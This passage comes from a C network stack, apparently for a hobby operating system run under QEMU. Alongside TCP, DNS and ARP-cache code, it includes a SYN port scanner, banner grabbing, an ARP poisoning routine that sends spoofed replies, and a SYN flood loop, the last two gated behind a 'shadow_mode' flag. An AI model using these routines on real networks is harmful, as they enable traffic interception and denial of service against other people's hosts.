    {
        uint32_t ip = dst_ip;
        dstip[0]=(uint8_t)(ip&0xFF); dstip[1]=(uint8_t)((ip>>8)&0xFF); dstip[2]=(uint8_t)((ip>>16)&0xFF); dstip[3]=(uint8_t)((ip>>24)&0xFF);
    }
    uint16_t csum = tcp_checksum(srcip, dstip, pkt, 20);
    pkt[16]=(uint8_t)(csum>>8); pkt[17]=(uint8_t)(csum&0xFF);
    return net_raw_ip_send(dst_ip, 6, pkt, 20);
}

/* TCP response tracker globals (set in handle_ip for TCP) */
volatile uint16_t last_tcp_dst_port = 0;
volatile uint8_t last_tcp_flags = 0;
volatile uint32_t last_tcp_src_ip = 0;
volatile uint32_t tcp_rx_seq = 0;

/* Phase 13: captured TCP response payload */
volatile int tcp_resp_ready = 0;
volatile int tcp_resp_len = 0;
uint8_t tcp_resp_buf[512];

/* Phase 12: scan state for the Sombra desktop window */
#define SCAN_ARP_MAX 32
static struct { uint32_t ip; uint8_t mac[6]; } scan_arp_last[SCAN_ARP_MAX];
static int scan_arp_last_n = 0;
void scan_reset_arp(void) { scan_arp_last_n = 0; }
void scan_record_arp(uint32_t ip, const uint8_t mac[6]) {
    if (scan_arp_last_n >= SCAN_ARP_MAX) return;
    scan_arp_last[scan_arp_last_n].ip = ip;
    for (int i = 0; i < 6; i++) scan_arp_last[scan_arp_last_n].mac[i] = mac[i];
    scan_arp_last_n++;
}
int scan_last_arp_count(void) { return scan_arp_last_n; }
void scan_last_arp_get(int idx, uint32_t *ip, uint8_t mac[6]) {
    if (idx < 0 || idx >= scan_arp_last_n) {
        if (ip) *ip = 0;
        if (mac) for (int i = 0; i < 6; i++) mac[i] = 0;
        return;
    }
    if (ip) *ip = scan_arp_last[idx].ip;
    if (mac) for (int i = 0; i < 6; i++) mac[i] = scan_arp_last[idx].mac[i];
}

#define SCAN_PORT_MAX 256
static scan_result_t scan_port_last[SCAN_PORT_MAX];
static int scan_port_last_n = 0;
int scan_last_port_count(void) { return scan_port_last_n; }

/* Phase 13: tcp response clear */
void tcp_resp_clear(void) { tcp_resp_ready = 0; tcp_resp_len = 0; }

/* Phase 13: arp cache dump helpers */
int arp_cache_count(void) {
    int n = 0;
    for (int i = 0; i < ARP_CACHE; i++) if (arp_cache[i].used) n++;
    return n;
}
int arp_cache_get_entry(int idx, uint32_t *ip, uint8_t mac[6]) {
    int cur = 0;
    for (int i = 0; i < ARP_CACHE; i++) {
        if (!arp_cache[i].used) continue;
        if (cur == idx) {
            if (ip) *ip = (uint32_t)arp_cache[i].ip[0] | ((uint32_t)arp_cache[i].ip[1] << 8) | ((uint32_t)arp_cache[i].ip[2] << 16) | ((uint32_t)arp_cache[i].ip[3] << 24);
            if (mac) for (int k = 0; k < 6; k++) mac[k] = arp_cache[i].mac[k];
            return 0;
        }
        cur++;
    }
    return -1;
}
int scan_last_port_get(int idx, uint16_t *port, int *state, int *rtt) {
    if (idx < 0 || idx >= scan_port_last_n) return -1;
    if (port) *port = scan_port_last[idx].port;
    if (state) *state = scan_port_last[idx].state;
    if (rtt) *rtt = scan_port_last[idx].rtt_ticks;
    return 0;
}

/* scan ports */
int scan_ports(uint32_t ip, uint16_t start, uint16_t end, scan_result_t *results, int maxres) {
    if (!net_present()) return -1;
    if (maxres <= 0 || !results) return -1;
    int nres = 0;
    uint16_t seqbase = 1000;
    int wide = ((int)end - (int)start) > 32;
    int spin_budget = wide ? 5000 : 16000;
    scan_port_last_n = 0;
    uint64_t scan_start = pit_ticks();
    for (uint16_t port = start; port <= end && nres < maxres; port++) {
        if ((int)(pit_ticks() - scan_start) > 6000) break;
        if (port == 0) continue;
        uint64_t t0 = pit_ticks();
        uint32_t c0 = tcp_rx_seq;
        tcp_send_syn(ip, port, 40000 + (port % 1000), seqbase + port);
        /* wait for response (bounded poll budget, no reliance on timer IRQs) */
        int state = 2; /* 2 = filtered/timeout */
        for (int spin = 0; spin < spin_budget; spin++) {
            net_poll();
            if (tcp_rx_seq != c0 && last_tcp_dst_port == (40000 + (port % 1000))) {
                /* response received */
                if (last_tcp_flags & 0x12) { state = 0; } /* SYN-ACK => open */
                else if (last_tcp_flags & 0x04) { state = 1; } /* RST => closed */
                break;
            }
            __asm__ volatile("pause");
        }
        int rtt = (int)(pit_ticks() - t0);
        results[nres].port = port;
        results[nres].state = state;
        results[nres].rtt_ticks = rtt;
        if (scan_port_last_n < SCAN_PORT_MAX) {
            scan_port_last[scan_port_last_n].port = port;
            scan_port_last[scan_port_last_n].state = state;
            scan_port_last[scan_port_last_n].rtt_ticks = rtt;
            scan_port_last_n++;
        }
        nres++;
        /* small delay */
    }
    return nres;
}

/* scan arp */
int scan_arp(uint32_t base_ip, int *found_count) {
    if (!net_present()) return -1;
    int found = 0;
    uint32_t net = base_ip & 0x00FFFFFFu;
    /* scan common QEMU/user-net hosts first, then a few */
    int list[6] = {1,2,3,4,15,254};
    scan_reset_arp();
    for (int k = 0; k < 6; k++) {
        uint32_t ipu = net | ((uint32_t)list[k] << 24);
        uint8_t mac[6];
        if (net_arp_resolve(ipu, mac, 2) == 0) {
            found++;
            scan_record_arp(ipu, mac);
        }
    }
    if (found_count) *found_count = found;
    return found;
}

/* tcp send payload segment with given flags */
int tcp_send_seg(uint32_t dst_ip, uint16_t dst_port, uint16_t src_port,
                        uint32_t seq, uint8_t flags, const void *data, size_t len) {
    uint8_t pkt[320];
    if (len > 280) len = 280;
    for (size_t i = 0; i < 20 + len; i++) pkt[i] = 0;
    pkt[0] = (uint8_t)(src_port >> 8); pkt[1] = (uint8_t)(src_port & 0xFF);
    pkt[2] = (uint8_t)(dst_port >> 8); pkt[3] = (uint8_t)(dst_port & 0xFF);
    pkt[4]=(uint8_t)(seq>>24); pkt[5]=(uint8_t)(seq>>16); pkt[6]=(uint8_t)(seq>>8); pkt[7]=(uint8_t)(seq);
    pkt[12] = (5 << 4);
    pkt[13] = flags;
    pkt[14] = 0xFF; pkt[15] = 0xFF;
    if (data && len > 0) {
        const uint8_t *d = (const uint8_t *)data;
        for (size_t i = 0; i < len; i++) pkt[20 + i] = d[i];
    }
    uint8_t srcip[4], dstip[4];
    {
        const char *s = net_ip_str();
        uint32_t parts[4] = {0,0,0,0}; int pi = 0;
        for (int i = 0; s[i] && pi < 4; i++) {
            if (s[i] >= '0' && s[i] <= '9') parts[pi] = parts[pi]*10 + (uint32_t)(s[i]-'0');
            else if (s[i] == '.') pi++;
            else break;
        }
        srcip[0]=(uint8_t)parts[0]; srcip[1]=(uint8_t)parts[1]; srcip[2]=(uint8_t)parts[2]; srcip[3]=(uint8_t)parts[3];
    }
    dstip[0]=(uint8_t)(dst_ip&0xFF); dstip[1]=(uint8_t)((dst_ip>>8)&0xFF);
    dstip[2]=(uint8_t)((dst_ip>>16)&0xFF); dstip[3]=(uint8_t)((dst_ip>>24)&0xFF);
    uint16_t csum = tcp_checksum(srcip, dstip, pkt, 20 + len);
    pkt[16]=(uint8_t)(csum>>8); pkt[17]=(uint8_t)(csum&0xFF);
    return net_raw_ip_send(dst_ip, 6, pkt, 20 + len);
}

/* tcp connect client */
static int tcp_got_response = 0;
int tcp_last_got_response(void) { return tcp_got_response; }
int tcp_connect(uint32_t ip, uint16_t port, const void *data, size_t len, int *rtt_ticks) {
    if (!net_present()) return -1;
    tcp_got_response = 0;
    uint64_t t0 = pit_ticks();
    uint16_t sp = 50000;
    uint32_t c0 = tcp_rx_seq;
    tcp_send_syn(ip, port, sp, 2000);
    /* wait syn-ack (bounded) */
    int ok = 0;
    for (int spin = 0; spin < 400000; spin++) {
        net_poll();
        if (tcp_rx_seq != c0 && last_tcp_dst_port == sp) {
            if (last_tcp_flags & 0x12) { ok = 1; break; }
            if (last_tcp_flags & 0x04) break; /* RST: refused */
        }
        __asm__ volatile("pause");
    }
    if (rtt_ticks) *rtt_ticks = (int)(pit_ticks() - t0);
    if (!ok) return -1;
    if (data && len > 0) {
        uint32_t c1 = tcp_rx_seq;
        tcp_send_seg(ip, port, sp, 2001, 0x18, data, len);
        for (int spin = 0; spin < 200000; spin++) {
            net_poll();
            if (tcp_rx_seq != c1) { tcp_got_response = 1; break; }
            __asm__ volatile("pause");
        }
    }
    return 0;
}

/* arp poison */
static int poison_active = 0;
static uint32_t poison_target = 0;
static uint32_t poison_spoofed = 0;
int arp_poison(uint32_t target_ip, uint32_t spoofed_ip, int count) {
    if (!shadow_mode) return -1;
    if (!net_present()) return -1;
    poison_active = 1;
    poison_target = target_ip;
    poison_spoofed = spoofed_ip;
    /* send count arp replies */
    for (int i = 0; i < count && poison_active; i++) {
        uint8_t tmac[6];
        uint8_t tip[4] = { (uint8_t)(target_ip&0xFF),(uint8_t)((target_ip>>8)&0xFF),(uint8_t)((target_ip>>16)&0xFF),(uint8_t)((target_ip>>24)&0xFF) };
        if (net_arp_resolve(target_ip, tmac, 60) != 0) {
            /* broadcast */
            for (int k=0;k<6;k++) tmac[k]=0xFF;
        }
        /* build arp reply claiming spoofed_ip is at our mac */
        struct arp_pkt a;
        a.htype = htons(1); a.ptype = htons(0x0800); a.hlen=6; a.plen=4; a.oper = htons(2);
        memcpy_u8(a.sha, e1000_mac(), 6);
        uint8_t sip[4] = { (uint8_t)(spoofed_ip&0xFF),(uint8_t)((spoofed_ip>>8)&0xFF),(uint8_t)((spoofed_ip>>16)&0xFF),(uint8_t)((spoofed_ip>>24)&0xFF) };
        memcpy_u8(a.spa, sip, 4);
        memcpy_u8(a.tha, tmac, 6);
        memcpy_u8(a.tpa, tip, 4);
        uint8_t bcast[6]={0xFF,0xFF,0xFF,0xFF,0xFF,0xFF};
        eth_send(tmac[0]==0xFF?bcast:tmac, ETH_TYPE_ARP, &a, sizeof(a));
        /* delay (bounded spin: timer IRQs may be slow or missing under QEMU TCG) */
        uint64_t s = pit_ticks();
        for (int d = 0; d < 300000 && (int)(pit_ticks()-s) < 200; d++) { net_poll(); __asm__ volatile("pause"); }
    }
    poison_active = 0;
    return 0;
}
void arp_poison_stop(void) { poison_active = 0; }
int arp_poison_active(void) { return poison_active; }

/* syn flood */
static int flood_active = 0;
int syn_flood(uint32_t ip, uint16_t port, int count) {
    if (!shadow_mode) return -1;
    if (!net_present()) return -1;
    flood_active = 1;
    int sent = 0;
    for (int i = 0; i < count && flood_active; i++) {
        tcp_send_syn(ip, port, (uint16_t)(30000 + (i % 1000)), 5000 + i);
        sent++;
        if (i % 50 == 0) {
            uint64_t s = pit_ticks();
            for (int d = 0; d < 30000 && (int)(pit_ticks()-s) < 20; d++) { __asm__ volatile("pause"); }
        }
    }
    flood_active = 0;
    return sent;
}
void syn_flood_stop(void) { flood_active = 0; }
int syn_flood_active(void) { return flood_active; }

/* ---- Phase 15: DNS query ---- */
int dns_query(uint32_t server_ip, const char *name, char *out, size_t outsz, int *rtt_ticks) {
    if (!net_present()) return -1;
    if (!name || !*name) return -1;
    uint64_t t0 = pit_ticks();
    /* build query */
    uint8_t qbuf[256]; int qi = 0;
    uint16_t id = 0x1234;
    qbuf[qi++] = (uint8_t)(id >> 8); qbuf[qi++] = (uint8_t)(id & 0xFF);
    qbuf[qi++] = 0x01; qbuf[qi++] = 0x00; /* flags: recursion desired */
    qbuf[qi++] = 0x00; qbuf[qi++] = 0x01; /* qdcount */
    qbuf[qi++] = 0x00; qbuf[qi++] = 0x00; /* ancount */
    qbuf[qi++] = 0x00; qbuf[qi++] = 0x00; /* nscount */
    qbuf[qi++] = 0x00; qbuf[qi++] = 0x00; /* arcount */
    /* encode name */
    /* handle single label or dotted name */
    /* We'll encode each dot-separated label */
    static char tmpname[256];
    int ti = 0; while (name[ti] && ti < 255) { tmpname[ti] = name[ti]; ti++; }
    tmpname[ti] = 0;
    int pos = 0;
    while (tmpname[pos]) {
        /* find next dot */
        int start = pos;
        while (tmpname[pos] && tmpname[pos] != '.') pos++;
        int lablen = pos - start;
        if (lablen > 63) lablen = 63;
        if (lablen > 0 && qi + 1 + lablen < 250) {
            qbuf[qi++] = (uint8_t)lablen;
            for (int k = 0; k < lablen; k++) qbuf[qi++] = (uint8_t)tmpname[start + k];
        }
        if (tmpname[pos] == '.') pos++;
    }
    qbuf[qi++] = 0; /* root */
    /* type A */
    qbuf[qi++] = 0x00; qbuf[qi++] = 0x01;
    /* class IN */
    qbuf[qi++] = 0x00; qbuf[qi++] = 0x01;

    /* send via UDP to port 53 */
    int sr = net_udp_send(server_ip, 53, 53000, qbuf, (size_t)qi);
    if (sr < 0) { if (rtt_ticks) *rtt_ticks = (int)(pit_ticks()-t0); return -1; }

    /* wait for response */
    uint8_t rbuf[512];
    int n = net_udp_recv(53000, rbuf, sizeof(rbuf), 2000);
    if (rtt_ticks) *rtt_ticks = (int)(pit_ticks()-t0);
    if (n < 12) return -2; /* timeout/no response */

    /* parse response header */
    uint16_t rid = ((uint16_t)rbuf[0] << 8) | rbuf[1];
    (void)rid;
    uint16_t flags = ((uint16_t)rbuf[2] << 8) | rbuf[3];
    uint16_t qd = ((uint16_t)rbuf[4] << 8) | rbuf[5];
    uint16_t an = ((uint16_t)rbuf[6] << 8) | rbuf[7];
    if ((flags & 0x8000) == 0) return -2; /* not a response */
    if (an == 0) {
        /* NXDOMAIN or no answer */
        if (out && outsz > 0) {
            const char *m = "dns: no answer";
            size_t i = 0; while (m[i] && i < outsz-1) { out[i]=m[i]; i++; } out[i]=0;
        }
        return -3;
    }
    /* skip question section */
    int pos2 = 12;
    /* skip qd questions */
    for (int qi2 = 0; qi2 < qd && pos2 < n; qi2++) {
        /* skip name */
        while (pos2 < n && rbuf[pos2] != 0) {
            if ((rbuf[pos2] & 0xC0) == 0xC0) { pos2 += 2; break; }
            pos2 += rbuf[pos2] + 1;
        }
        if (pos2 < n && rbuf[pos2] == 0) pos2++;
        pos2 += 4; /* type + class */
    }
    /* parse answers */
    for (int ai = 0; ai < an && pos2 < n; ai++) {
        /* skip name (may be pointer) */
        if ((rbuf[pos2] & 0xC0) == 0xC0) pos2 += 2;
        else {
            while (pos2 < n && rbuf[pos2] != 0) pos2 += rbuf[pos2] + 1;
            if (pos2 < n) pos2++;
        }
        if (pos2 + 10 > n) break;
        uint16_t atype = ((uint16_t)rbuf[pos2] << 8) | rbuf[pos2+1];
        uint16_t aclass = ((uint16_t)rbuf[pos2+2] << 8) | rbuf[pos2+3];
        /* uint32_t ttl = ... */
        uint16_t rdlen = ((uint16_t)rbuf[pos2+8] << 8) | rbuf[pos2+9];
        pos2 += 10;
        if (atype == 1 && aclass == 1 && rdlen == 4 && pos2 + 4 <= n) {
            /* A record */
            uint8_t a = rbuf[pos2], b = rbuf[pos2+1], c = rbuf[pos2+2], d = rbuf[pos2+3];
            if (out && outsz > 0) {
                /* build "dns: name -> a.b.c.d" */
                char buf[128]; int bi = 0;
                const char *pr = "dns: "; while (*pr && bi < 120) buf[bi++] = *pr++;
                const char *nn = name; while (*nn && bi < 120) buf[bi++] = *nn++;
                const char *ar = " -> "; while (*ar && bi < 120) buf[bi++] = *ar++;
                /* print ip */
                uint8_t ipb[4] = {a,b,c,d};
                for (int k = 0; k < 4; k++) {
                    char nb[4]; int ni = 0; uint8_t vv = ipb[k];
                    if (vv == 0) nb[ni++] = '0';
                    while (vv > 0) { nb[ni++] = '0' + (vv % 10); vv /= 10; }
                    nb[ni] = 0;
                    for (int x = 0, y = ni - 1; x < y; x++, y--) { char t = nb[x]; nb[x] = nb[y]; nb[y] = t; }
                    for (int z = 0; nb[z] && bi < 120; z++) buf[bi++] = nb[z];
                    if (k < 3 && bi < 120) buf[bi++] = '.';
                }
                buf[bi] = 0;
                size_t i = 0; while (buf[i] && i < outsz - 1) { out[i] = buf[i]; i++; } out[i] = 0;
            }
            return 0;
        }
        pos2 += rdlen;
    }
    if (out && outsz > 0) {
        const char *m = "dns: no A record";
        size_t i = 0; while (m[i] && i < outsz-1) { out[i]=m[i]; i++; } out[i]=0;
    }
    return -3;
}

/* ---- Phase 15: banner grab ---- */
int banner_grab(uint32_t ip, uint16_t port, char *out, size_t outsz, int *rtt_ticks) {
    if (!net_present()) return -1;
    tcp_resp_clear();
    uint64_t t0 = pit_ticks();
    uint16_t sp = 50002;
    uint32_t c0 = tcp_rx_seq;
    tcp_send_syn(ip, port, sp, 3000);
    int ok = 0;
    for (int spin = 0; spin < 400000; spin++) {
        net_poll();
        if (tcp_rx_seq != c0 && last_tcp_dst_port == sp) {
            if (last_tcp_flags & 0x12) { ok = 1; break; }
            if (last_tcp_flags & 0x04) break;
        }
        __asm__ volatile("pause");
    }
    if (rtt_ticks) *rtt_ticks = (int)(pit_ticks() - t0);
    if (!ok) return -1;
    /* wait for banner data (server sends on connect) */
    for (int spin = 0; spin < 400000; spin++) {
        net_poll();
        if (tcp_resp_ready) break;
        __asm__ volatile("pause");
    }
    if (out && outsz > 0) {
        if (tcp_resp_ready && tcp_resp_len > 0) {
            size_t n = (size_t)tcp_resp_len;
            if (n >= outsz) n = outsz - 1;
            /* sanitize: only printable */
            size_t bi = 0;
            for (size_t i = 0; i < n && bi < outsz - 1; i++) {
                char c = (char)tcp_resp_buf[i];
                if (c == '\r' || c == '\n') { if (bi > 0 && out[bi-1] != ' ') out[bi++] = ' '; }
                else if (c >= 32 && c < 127) out[bi++] = c;
            }
            out[bi] = 0;
            if (bi == 0) { const char *m = "(no banner)"; size_t i=0; while (m[i] && i<outsz-1){out[i]=m[i];i++;} out[i]=0; }
